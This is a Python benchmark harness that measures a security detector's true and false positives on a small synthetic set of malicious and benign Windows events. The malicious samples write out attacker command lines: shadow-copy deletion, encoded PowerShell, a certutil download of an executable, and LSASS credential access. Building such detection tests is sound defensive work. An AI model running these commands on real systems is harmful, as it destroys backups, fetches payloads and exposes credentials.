"""Detection & false-positive benchmark harness.

NOTE: Measures ONLY the provided sample corpus. Never cite synthetic results as real-world accuracy.
"""

from __future__ import annotations

import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from rakshak.detection import Detector  # noqa: E402
from rakshak.models import Event, Kind  # noqa: E402

MALICIOUS = [
    Event(Kind.PROCESS_START, "bench", "vss", {"cmdline": "vssadmin delete shadows /all"}),
    Event(Kind.PROCESS_START, "bench", "ps", {"cmdline": "powershell -enc SQBFAFgAKAAxACkA"}),
    Event(Kind.PROCESS_START, "bench", "pwsh", {"cmdline": "pwsh.exe -enc SQBFAFgAKAAxACkA"}),
    Event(Kind.PROCESS_START, "bench", "dl", {"cmdline": "certutil -urlcache -f https://x/a.exe"}),
    Event(Kind.PROCESS_START, "bench", "off",
          {"name": "cmd.exe", "parent": "winword.exe", "cmdline": "cmd.exe /c whoami"}),
    Event(Kind.FILE_NEW, "bench", "dbl", {"path": r"C:\Users\a\Downloads\invoice.pdf.exe"}),
    Event(Kind.FILE_CANARY, "bench", "canary", {"path": r"C:\Users\a\Documents\decoy.xlsx"}),
    Event(Kind.PROCESS_ACCESS, "bench", "lsass",
          {"process": "dump.exe", "target_image": r"C:\Windows\System32\lsass.exe",
           "granted_access": "0x1010"}),
]
BENIGN = [
    Event(Kind.PROCESS_START, "bench", "np",
          {"name": "notepad.exe", "parent": "explorer.exe", "cmdline": "notepad.exe notes.txt"}),
    Event(Kind.PROCESS_START, "bench", "chr",
          {"name": "chrome.exe", "parent": "explorer.exe", "cmdline": "chrome.exe https://ok"}),
    Event(Kind.PROCESS_START, "bench", "py",
          {"name": "python.exe", "parent": "cmd.exe", "cmdline": "python.exe -m pytest"}),
    Event(Kind.FILE_NEW, "bench", "pdf", {"path": r"C:\Users\a\Downloads\report.pdf"}),
    Event(Kind.FILE_NEW, "bench", "zip", {"path": r"C:\Users\a\Downloads\photos.zip"}),
    Event(Kind.NETWORK_CONNECT, "bench", "web",
          {"ip": "93.184.216.34", "port": 443, "process": "chrome.exe"}),
]


def main() -> int:
    detector = Detector()
    t0 = time.perf_counter()
    tp = sum(1 for e in MALICIOUS if detector.inspect(e))
    fp = sum(1 for e in BENIGN if detector.inspect(e))
    elapsed_ms = (time.perf_counter() - t0) * 1000
    result = {
        "disclaimer": "Synthetic corpus only; does not represent real-world accuracy.",
        "tp": tp, "fn": len(MALICIOUS) - tp,
        "fp": fp, "tn": len(BENIGN) - fp,
        "elapsed_ms": round(elapsed_ms, 2),
    }
    print(json.dumps(result, indent=2))
    return 0 if tp == len(MALICIOUS) and fp == 0 else 1


if __name__ == "__main__":
    raise SystemExit(main())
